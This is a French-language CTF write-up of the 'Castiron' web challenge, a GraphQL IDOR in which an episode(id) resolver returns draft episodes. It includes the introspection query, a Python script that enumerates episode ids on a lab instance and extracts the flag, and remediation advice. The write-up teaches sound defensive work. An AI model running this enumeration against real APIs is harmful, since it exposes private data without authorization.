---
title: "Hack The Holidays CTF 2026 : Castiron (Web, GraphQL IDOR)"
description: "Un épisode de podcast non publié, accessible par son identifiant."
date: 2026-12-28 21:10:00 +0000
categories: [Writeups, Hack The Holidays CTF 2026]
hidden: true
tags: [ctf, hacktheholidays, web, graphql, idor, broken-access-control]
---

## Résumé du challenge

| Attribut | Détails |
|:---|:---|
| **Événement** | [Hack The Holidays CTF 2026](https://peshawarpentesters.org/) |
| **Catégorie** | Web / IDOR (BOLA) via GraphQL |
| **Difficulté** | Medium (150 pts) |
| **Plateforme** | WebVerse Labs |
| **Flag** | `WEBVERSE{ece3af0b3da47228eccd979b0007b912}` |
| **Résolu par** | **0xR3v3ng3r** |

---

### IDOR sur un resolver GraphQL qui ignore le statut de publication

**Présentation.** Castiron est une plateforme d'hébergement de podcasts. On parcourt l'annuaire, on ouvre une émission et on écoute des épisodes publics. Quand une application a une notion « publié / non publié » et une API pour aller chercher un élément par identifiant, on pense immédiatement à une IDOR (Insecure Direct Object Reference) : demander un identifiant qu'on n'est pas censé voir.

**Reconnaissance : une API GraphQL.** En inspectant le JavaScript du front (`/public/js/studio.js`), l'application s'appuie sur une API GraphQL exposée sur `/graphql`. GraphQL est intéressant pour un attaquant car il est souvent auto-documenté : on peut interroger son schéma (introspection) pour connaître toutes les requêtes disponibles. L'introspection révèle, entre autres :

```graphql
type Query {
  shows: [Show]
  show(slug: String!): Show
  episodes(showSlug: String!): [Episode]
  featured(limit: Int): [Episode]
  episode(id: ID!): Episode      # recuperation d'un episode PAR ID
  studio: Studio
}
```

![Introspection du schéma GraphQL](/assets/img/posts/hack-the-holidays-2026/castiron/fig1_schema.png){: .shadow .rounded-10 }

La requête `episode(id)` saute aux yeux : elle renvoie un épisode à partir de son identifiant numérique, indépendamment de l'émission. Un candidat parfait pour une IDOR.

**La vulnérabilité : `episode(id)` ne vérifie pas la publication.** Les listes publiques (`episodes(showSlug)`, `featured`) ne renvoient que des épisodes publiés. Mais `episode(id)` va chercher l'objet directement par sa clé primaire, sans contrôler son statut (`published` / `draft`) ni les droits du demandeur. En énumérant simplement les identifiants `1, 2, 3, ...`, on accède aussi aux épisodes en brouillon, invisibles dans l'interface publique. On demande pour chaque id le statut et les notes :

```graphql
query($id: ID!){ episode(id:$id){ id title status showNotes } }
```

**Capture du flag.** En parcourant les ids, l'épisode id = 7 (« The Last Pour ») ressort avec `status: "draft"`. Ses notes contiennent une clé d'accès de prévisualisation :

![Épisode draft id=7 et son flag](/assets/img/posts/hack-the-holidays-2026/castiron/fig2_flag.png){: .shadow .rounded-10 }

```
episode 7 : status='draft'  title='The Last Pour'
showNotes: "...Preview access key: WEBVERSE{ece3af0b3da47228eccd979b0007b912}"
```

**Flag :** `WEBVERSE{ece3af0b3da47228eccd979b0007b912}`

### Exploit final (script A vers Z)

`exploit.py` interroge `/graphql` en boucle sur `episode(id)` pour `id = 1..40`, affiche le statut de chaque épisode et extrait le flag des notes du brouillon.

```bash
python exploit.py https://<instance>.mystery-challenges.webverselabs-pro.com
```

{% raw %}
```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Exploit A-Z - Challenge "Castiron" (Hack The Holiday's 2026, MEDIUM, 150 pts)
-----------------------------------------------------------------------------
Hebergeur de podcasts. Le front interroge une API GraphQL (/graphql). La query
`episode(id)` renvoie un episode PAR SON ID, sans verifier son statut de
publication : c'est une IDOR qui expose les episodes en brouillon (draft).
En enumerant les ids, on trouve un episode non publie dont les showNotes
contiennent une "Preview access key" = le flag.

Usage : python exploit.py https://<instance>...
"""
import sys, re, requests

BASE = sys.argv[1].rstrip("/") if len(sys.argv) > 1 else "http://localhost"

def gql(query, variables=None):
    r = requests.post(BASE + "/graphql",
                      json={"query": query, "variables": variables or {}}, timeout=20)
    return r.json()

Q = """query($id: ID!){ episode(id:$id){ id title status showNotes } }"""

def main():
    for i in range(1, 41):
        try:
            data = gql(Q, {"id": str(i)}).get("data", {}).get("episode")
        except Exception:
            continue
        if not data:
            continue
        print(f"[*] episode {i}: status={data.get('status')!r} title={data.get('title')!r}")
        blob = (data.get("showNotes") or "")
        m = re.search(r"WEBVERSE\{[^}]+\}", blob)
        if m:
            print("\n[+] FLAG (episode draft id=%s) :" % i, m.group(0))
            return
    print("[-] flag non trouve dans episodes 1..40")

if __name__ == "__main__":
    main()
```
{% endraw %}

### Analyse

**Le chemin d'attaque de A à Z.** Le front révèle une API GraphQL sur `/graphql`. Son introspection expose une requête `episode(id)` qui retourne un épisode par identifiant. Contrairement aux listes publiques, cette requête ne filtre pas sur le statut de publication : en énumérant les identifiants, on atteint les épisodes en brouillon. L'épisode `id=7` (non publié) contient, dans ses notes, une « Preview access key » qui est le flag.

**La logique derrière le challenge.** C'est une référence directe non sécurisée (IDOR, CWE-639) doublée d'un défaut de contrôle d'accès au niveau objet, précisément la catégorie API1 (BOLA) du OWASP API Security Top 10. Le piège classique de GraphQL est de croire que, parce qu'une donnée n'est pas listée dans l'UI, elle est protégée : en réalité, chaque resolver doit appliquer ses propres contrôles. Ici, le resolver `episode(id)` renvoie l'objet brut depuis la base sans vérifier ni le statut `draft/published`, ni que le demandeur a le droit de le voir. L'introspection GraphQL, souvent laissée active, facilite encore la découverte de cette surface. Le secret (clé de prévisualisation) a par ailleurs été mis dans un champ de données métier (`showNotes`) accessible via l'API, ce qui aggrave la fuite.

**Comment corriger les failles.** Chaque resolver doit appliquer l'autorisation au niveau de l'objet : `episode(id)` ne doit retourner un épisode que s'il est publié, ou si l'utilisateur authentifié a le droit de le voir (brouillon de sa propre émission, rôle éditeur). Il faut filtrer systématiquement sur le `status` pour les accès anonymes, et ne jamais se reposer sur le simple fait qu'un identifiant n'est « pas listé ». En complément : désactiver l'introspection en production pour réduire la surface de reconnaissance, utiliser des identifiants non devinables (UUID) pour rendre l'énumération plus difficile, et surtout ne pas stocker de secrets (clés d'accès) dans des champs de contenu exposés par l'API ; un secret de prévisualisation doit être un jeton éphémère vérifié côté serveur, jamais une chaîne lisible dans les notes de l'épisode.

---

*Challenge résolu par **0xR3v3ng3r***
